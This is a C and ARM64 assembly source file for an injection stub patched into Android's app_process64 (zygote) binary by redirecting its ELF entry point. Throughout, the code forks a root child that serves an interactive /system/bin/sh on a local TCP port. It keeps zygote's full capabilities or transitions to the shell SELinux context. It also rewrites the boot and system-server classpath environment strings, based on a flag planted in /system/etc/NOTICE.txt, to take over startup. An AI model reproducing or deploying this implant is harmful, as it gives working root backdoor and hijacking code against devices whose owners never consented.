/*
 * zhook.c — injection stub for stock app_process64 (staged as .z1i).
 *
 * The injector:
 *   - links this blob at vaddr 0x3250 (dead VA inside the RX segment),
 *     grows the RX PHDR filesz/memsz 0x1250 -> 0x2000 (ends exactly at
 *     the RW segment, no overlap), and patches e_entry -> 0x3250.
 *   - the file bytes 0x3250..0x4000 were section-free padding.
 *
 * Runtime: kernel -> linker64 (relocates, no RELA entries for this blob:
 * everything is PC-relative) -> jumps to e_entry = zhook_entry with the
 * untouched argc/argv/envp/auxv stack. We fork the root server child,
 * return (AAPCS restores sp), then br back to the original zygote entry
 * (load_base + 0x2000, computed at runtime from `adr` — the blob has no
 * idea where it was loaded). BTI is unenforced (no GNU property note)
 * and the target begins with `bti j` = BR-compatible anyway.
 *
 * Root = TCP 127.0.0.1:39546 -> accept -> dup2 -> /system/bin/sh -i.
 * The child keeps the ZYGOTE domain (no setcon): uid0 + full caps =
 * mounts, dyntransitions to system_server, everything later phases
 * need. This is the only code that must fit the3504-byte gap, so all
 * diagnostics from the loop build are stripped.
 */
typedef unsigned long ul;

static long sc(long n, long a, long b, long c, long d, long e, long f)
{
	register long x8 __asm__("x8") = n;
	register long x0 __asm__("x0") = a;
	register long x1 __asm__("x1") = b;
	register long x2 __asm__("x2") = c;
	register long x3 __asm__("x3") = d;
	register long x4 __asm__("x4") = e;
	register long x5 __asm__("x5") = f;

	__asm__ volatile("svc	0"
			 : "+r"(x0), "+r"(x8)
			 : "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5)
			 : "memory", "cc");
	return x0;
}

/* dyntransition to shell in the CURRENT (forked) process */
static long setcon_shell(void)
{
	long fd = sc(56, -100, (ul)"/proc/self/attr/current", 1, 0, 0, 0);
	long r;

	if (fd < 0)
		return fd;
	r = sc(64, fd, (ul)"u:r:shell:s0", 12, 0, 0, 0);
	(void)sc(57, fd, 0, 0, 0, 0, 0);
	return r;
}

static void setcomm(const char *s);
static void diecomm(const char *s);

#define SYS_socket 198
#define SYS_bind 200
#define SYS_listen 201
#define SYS_accept 202
#define SYS_dup2 24
#define SYS_close 57
#define SYS_fork 220
#define SYS_execve 221
#define SYS_exit 93
#define SYS_setsid 157

/* root shell over the accepted socket; never returns */
static void serve(long c)
{
	char *sh[3];
	char *envp[3];
	long p;

	p = sc(SYS_fork, 17, 0, 0, 0, 0, 0);
	if (p != 0) {
		(void)sc(SYS_close, c, 0, 0, 0, 0, 0);
		return;
	}
	/* child: interactive root shell, stdio = socket */
	sh[0] = (char *)"/system/bin/sh";
	sh[1] = (char *)"-i";
	sh[2] = 0;
	envp[0] = (char *)"PATH=/product/bin:/system/bin:/system/bin/xbin";
	envp[1] = (char *)"HOME=/data/local/tmp";
	envp[2] = 0;
	(void)sc(SYS_dup2, c, 0, 0, 0, 0, 0);
	(void)sc(SYS_dup2, c, 1, 0, 0, 0, 0);
	(void)sc(SYS_dup2, c, 2, 0, 0, 0, 0);
	if (c > 2)
		(void)sc(SYS_close, c, 0, 0, 0, 0, 0);
	sc(SYS_execve, (ul)"/system/bin/sh", (ul)sh, (ul)envp, 0, 0, 0);
	sc(SYS_exit, 127, 0, 0, 0, 0, 0);
}

/* create+bind+listen 127.0.0.1:39546 in the CURRENT domain.
 * returns the listening fd (>=0) or -errno.
 * NOTE: this blob has NO RW segment (the injector packs everything
 * into the RX gap) — file-scope WRITABLE variables SIGSEGV on store
 * (proved on the host: s_tcp=t faulted at0x3e00). State travels in
 * parameters only. */
static long srv_setup(void)
{
	long t, r, i;
	char b[16];

	t = sc(SYS_socket, 2, 1, 0, 0, 0, 0);	/* AF_INET, SOCK_STREAM */
	if (t < 0)
		return t;
	for (i = 0; i < 16; i++)
		b[i] = 0;
	b[0] = 2;			/* AF_INET */
	b[2] = (char)0x9a;		/* port 39546, network order */
	b[3] = (char)0x7a;
	b[4] = 127;
	b[7] = 1;			/* 127.0.0.1 */
	r = sc(SYS_bind, t, (ul)b, 16, 0, 0, 0);
	if (r != 0) {
		(void)sc(SYS_close, t, 0, 0, 0, 0, 0);
		return r;
	}
	r = sc(SYS_listen, t, 8, 0, 0, 0, 0);
	if (r != 0) {
		(void)sc(SYS_close, t, 0, 0, 0, 0, 0);
		return r;
	}
	return t;		/* success: the listening fd */
}

static void srv_loop(long t)
{
	long c;

	for (;;) {
		c = sc(SYS_accept, t, 0, 0, 0, 0, 0);
		if (c >= 0)
			serve(c);
	}
}

static void setcomm(const char *s)
{
	(void)sc(167, 15, (ul)s, 0, 0, 0, 0);
}

/* write one marker line (works only while still in zygote domain) */
static void mk1(const char *path, const char *s)
{
	long fd = sc(56, -100, (ul)path, 64 | 1 | 512, 0644, 0, 0);

	if (fd >= 0) {
		long n = 0;

		(void)sc(91, fd, 0644, 0, 0, 0, 0);	/* fchmod: zygote
		 * umask 0077 would leave 0600 (shell unreadable) */

		while (s[n])
			n++;
		(void)sc(64, fd, (ul)s, n, 0, 0, 0);
		(void)sc(57, fd, 0, 0, 0, 0, 0);
	}
}

/* server() failure reporting: comm-stage + sleep (a zygote-domain
 * parent reaps our zombie and would erase the comm otherwise) */
static void diecomm(const char *s)
{
	setcomm(s);
	for (;;)
		(void)sc(101, 0, 0, 0, 0, 0, 0);	/* nanosleep(inf) */
}

/* fork the server; parent returns to the asm shim.
 * NOT static: only the inline asm references it, and GCC cannot see
 * through asm (same reason payload.c keeps pw_main global). */
/* entry stack: argc @0, argv @8..., envp after argv's NULL */

/* read the flag+config prefix from NOTICE.txt (page-cache only: a
 * reboot restores the real file = flag gone = back to stock) */
static long read_flag(char *buf, long cap)
{
	long fd = sc(56, -100, (ul)"/system/etc/NOTICE.txt", 0, 0, 0, 0);
	long n = 0;

	if (fd < 0)
		return fd;
	while (n < cap) {
		long r = sc(63, fd, (ul)(buf + n), cap - n, 0, 0, 0);

		if (r <= 0)
			break;
		n += r;
	}
	(void)sc(57, fd, 0, 0, 0, 0, 0);
	return n;
}

/* key match: e starts with k (k includes the '=') */
static int keq(const char *e, const char *k)
{
	while (*k && *e == *k) {
		e++;
		k++;
	}
	return *k == 0;
}

/* parse "GUEST1\nBOOTCLASSPATH=...\nSYSTEMSERVERCLASSPATH=...\n" into
 * an envp (strings NUL-terminated in place), then APPEND the host's
 * original init env (ANDROID_ROOT, ANDROID_DATA, PATH, ... — OneOS's
 * pattern: inherit everything, override the classpath). getenv() returns
 * the FIRST match, so ours must come first. -1 = not our flag. */
static int flag_env(char *buf, long n, char **envp, unsigned long sp)
{
	long i, lines = 0;

	(void)envp;
	(void)sp;
	if (n < 6 || buf[0] != 'G' || buf[1] != 'U' || buf[2] != 'E' ||
	    buf[3] != 'S' || buf[4] != 'T' || buf[5] != '1')
		return -1;
	/* NUL-terminate each line in place (v4.8's segment walk relies
	 * on this) and require the two classpath lines. */
	for (i = 0; i < n; i++) {
		if (buf[i] == '\n') {
			buf[i] = 0;
			lines++;
		}
	}
	return lines >= 2 ? 0 : -1;
}

/* decimal of v at b (NUL-terminated); returns length */
static int zerr(char *b, long v)
{
	char t[6];
	int k = 0, n = 0;
	unsigned long u;

	if (v < 0) {
		b[n++] = '-';
		u = (unsigned long)(-v);
	} else {
		u = (unsigned long)v;
	}
	if (u == 0)
		t[k++] = '0';
	while (u && k < 5) {
		t[k++] = (char)('0' + (u % 10));
		u /= 10;
	}
	while (k)
		b[n++] = t[--k];
	b[n] = 0;
	return n;
}

/* --- v4.18 error log: steps -> /data/dalvik-cache/.zlog (0644) --- */
static void zlogw(const char *b, long n)
{
	long fd = sc(56, -100, (ul)"/data/dalvik-cache/.zlog",
		     0x441, 0x1a4, 0, 0);

	if (fd >= 0) {
		(void)sc(64, fd, (ul)b, n, 0, 0, 0);
		(void)sc(52, fd, 0x1a4, 0, 0, 0, 0);
		(void)sc(57, fd, 0, 0, 0, 0, 0);
	}
}
static void zlog(const char *s)
{
	long n = 0;

	while (s[n]) n++;
	zlogw(s, n);
}
static void zlogn(const char *t, long v)
{
	char b[48], d[20];
	long n = 0;
	int k = 0;

	while (t[n] && n < 30) { b[n] = t[n]; n++; }
	if (v < 0) { b[n++] = '-'; v = -v; }
	if (v == 0) d[k++] = '0';
	while (v) { d[k++] = (char)('0' + (v % 10)); v /= 10; }
	while (k && n < 46) b[n++] = d[--k];
	b[n++] = '\n';
	zlogw(b, n);
}
static void zsig_restorer(void)
{
	__asm__ volatile("mov x8, #139\n\tsvc #0");
}
static void zsig(int s)
{
	zlogn("sig", s);
	(void)sc(94, 0, 0, 0, 0, 0, 0);
}
static void zinstall(void)
{
	struct { ul h, f, r, m; } act;
	int i;

	act.h = (ul)zsig;
	act.f = 0x04000000L;
	act.r = (ul)zsig_restorer;
	act.m = 0;
	for (i = 4; i < 12; i++) {
		if (i == 9)
			continue;
		(void)sc(134, i, (ul)&act, 0, 8, 0, 0);
	}
}
static void zflag_store(const char *b, long n)
{
	long fd = sc(56, -100, (ul)"/data/dalvik-cache/.zflag",
		     0x241, 0x1a4, 0, 0);

	if (fd >= 0) {
		(void)sc(64, fd, (ul)b, n, 0, 0, 0);
		(void)sc(52, fd, 0x1a4, 0, 0, 0, 0);
		(void)sc(57, fd, 0, 0, 0, 0, 0);
	}
}
static long zflag_load(char *b, long cap)
{
	long fd = sc(56, -100, (ul)"/data/dalvik-cache/.zflag",
		     0, 0, 0, 0);
	long r;

	if (fd < 0)
		return -1;
	r = sc(63, fd, (ul)b, cap, 0, 0, 0);
	(void)sc(57, fd, 0, 0, 0, 0, 0);
	return r;
}
/* pre-jump child: watches the parent; on death logs "wgone" */
static void zwatch(void)
{
	long w = sc(SYS_fork, 17, 0, 0, 0, 0, 0);

	if (w == 0) {
		long pp = sc(110, 0, 0, 0, 0, 0, 0), ts[2];

		setcomm("zhW");
		for (;;) {
			if (sc(37, pp, 0, 0, 0, 0, 0) != 0) {
				zlog("wgone\n");
				sc(94, 0, 0, 0, 0, 0, 0);
			}
			ts[0] = 0;
			ts[1] = 500000000;
			(void)sc(101, (ul)ts, 0, 0, 0, 0, 0);
		}
	}
}

void zhook_c(unsigned long sp)
{
	long c;

	zinstall();

	/* takeover armed? NOTICE.txt starts with GUEST1 (flag+config) */
	{
		char fbuf[5120];
		char *envp[70];
		long fn = read_flag(fbuf, sizeof(fbuf));

		zlogn("f=", fn);
		if (fn <= 0) {
			fn = zflag_load(fbuf, sizeof(fbuf));
			zlogn("zf=", fn);
		}

		if (fn > 0 && flag_env(fbuf, fn, envp, sp) == 0) {
			/* forensics (dalvik-cache only — /data/local/tmp is avc-denied
			 * for zygote and the denial correlates with the SIGABRT loop) */
			{
				mk1("/data/dalvik-cache/.zh", "v416");
				zflag_store(fbuf, fn);
			}
			/* v4.5 IN-PLACE STRING REWRITE — no fork, no exec, no mmap,
			 * no /data/local/tmp, no envp array mutation. v4.4 died at
			 * the anon-mmap (SIGABRT SI_USER, pc=0x382c, x4 restarts in
			 * 5s cadence -> init critical recovery). Instead: overwrite
			 * the STOCK env strings on the entry stack (above sp, stable
			 * forever) with our flag lines — same pointers, same array,
			 * getenv() just sees new bytes. Then return; the shim br's
			 * to load_base+0x2000 (original entry). */
			{
				long argc = *(long *)sp;
				char **av = (char **)(sp + 8);
				char **oenv = av + argc + 1;
				long i;
				char *bcl = 0, *scl = 0, *arl = 0;

				for (i = 0; oenv[i]; i++) {
					const char *e = oenv[i];

					if (keq(e, "BOOTCLASSPATH="))
						bcl = oenv[i];
					else if (keq(e, "SYSTEMSERVERCLASSPATH="))
						scl = oenv[i];
					else if (keq(e, "ANDROID_ART_ROOT="))
						arl = oenv[i];
				}
				if (bcl && scl) {
					zlog("env\n");
					/* fbuf = "GUEST1\0BOOTCLASSPATH=...\0SYSTEMSERVER...\0"
					 * (flag_env converted newlines). Segment walk:
					 * skip GUEST1, copy line2 -> stock BOOTCL,
					 * line3 -> stock SS-CP. (The old from-start scans
					 * stopped at GUEST1's NUL and emptied both.) */
					char *p = fbuf;
					char *d;
					int k;

					while (*p) p++;
					p++;			/* past GUEST1's NUL */
					d = bcl; k = 0;
					while (*p && *p != '\n' && k < 4000)
						d[k++] = *p++;
					d[k] = 0;
					zlogn("b=", k);
					p++;	/* unconditional: we are AT line2's NUL;
					 * the old `if (*p)` guard skipped the advance
					 * and emptied SYSTEMSERVERCLASSPATH again */
					d = scl; k = 0;
					while (*p && *p != '\n' && k < 4000)
						d[k++] = *p++;
					d[k] = 0;
					zlogn("s=", k);
					/* v4.13: keep stock ANDROID_ART_ROOT — replacing
					 * it with ONEOS_GUEST=1 correlates with the
					 * silent ZygoteInit exit at +36ms (stock env
					 * zygote at the same moment boots fine). */
						/* v4.10 HOST-DRIVEN GO: poll the flag file for
						 * "GO2" (the HOST dwraps it after restoring
						 * app_process64 to byte-exact stock — host
						 * opens of the exe are proven harmless).
						 * zygote may read /system/etc/NOTICE.txt (it
						 * already does for the flag). The restore child
						 * dance is gone (its u466 exec kept failing:
						 * .z48c, no .rst). */
						/* self-COW our code page: mprotect(RW), dirty one
						 * byte (read+write same value = COW on MAP_PRIVATE),
						 * mprotect(RX). Without this the host restore of
						 * .orig rewrites the page-cache page under us and
						 * the next instruction fetch yields stock bytes
						 * (v4.10: SIGILL at18:51:53). */
						{
							long page, b;

							page = (long)zhook_c & ~4095L;
							if (sc(226, page, 4096, 7, 0, 0, 0) == 0) {
								volatile char *v =
									(volatile char *)(page + 0x300);
								b = *v;
								*v = (char)b;
								(void)sc(226, page, 4096, 5,
									0, 0, 0);
								zlog("cow\n");
							}
						}
						zlog("poll\n");
						for (;;) {
							char gb[4];
							long fd = sc(56, -100,
								(ul)"/system/etc/NOTICE.txt",
								0, 0, 0, 0);

							if (fd >= 0) {
								long r = sc(63, fd, (ul)gb, 3,
									0, 0, 0);

								(void)sc(57, fd, 0, 0, 0, 0, 0);
								if (r == 3 && gb[0] == 'G' &&
								    gb[1] == 'O' && gb[2] == '2')
									break;
							}
							{
								long ts[2];

								ts[0] = 1;
								ts[1] = 0;
								(void)sc(101, (ul)ts, 0, 0,
									0, 0, 0);
							}
						}
					zlog("go2\n");
					zwatch();
					setcomm("zhG");
					return; /* shim -> load_base+0x2000 = original entry */
				}
			}
		}
		/* flag malformed: fall through to normal host path */
	}

	/* normal host path: interactive root server (RPC removed — R1
	 * proved zygote cannot read /data/local/tmp, so the file poller
	 * never fired) */
	mk1("/data/dalvik-cache/.zh", "1");
	c = sc(SYS_fork, 17, 0, 0, 0, 0, 0);
	if (c == 0) {
		char e[10];
		long t;

		(void)sc(SYS_setsid, 0, 0, 0, 0, 0, 0);
		setcomm("zh0");
		t = srv_setup();
		if (t >= 0) {
			mk1("/data/dalvik-cache/.ze", "zOK");
			setcomm("zhZ");	/* ZYGOTE-domain root shell */
			srv_loop(t);
		}
		e[0] = 'z';
		zerr(e + 1, t);
		mk1("/data/dalvik-cache/.ze", e);
		if (setcon_shell() < 0)
			diecomm("zhD1");
		t = srv_setup();
		if (t >= 0) {
			setcomm("zhOK");
			srv_loop(t);
		}
		{
			char b[10];

			b[0] = 'z';
			b[1] = 'h';
			b[2] = 'B';
			zerr(b + 3, t);
			diecomm(b);
		}
	}
	/* parent: return -> original entry (host zygote) */
}

__asm__(
	".text\n"
	".global zhook_entry\n"
	".type zhook_entry, %function\n"
	"zhook_entry:\n"
	"	mov	x0, sp\n"
	"	bl	zhook_c\n"	/* x0 = entry stack; sp untouched */
	"	adr	x9, zhook_entry\n"	/* runtime addr = base+0x3250 */
	"	ldr	x10, .Ldelta\n"	/*0x2000 - 0x3250 = -0x1250 */
	"	add	x10, x9, x10\n"	/* base+0x2000 = original entry */
	"	br	x10\n"
	".Ldelta:\n"
	"	.quad	0x2000 - 0x3250\n"	/* original entry - our vaddr */
	".size zhook_entry, .-zhook_entry\n"
);
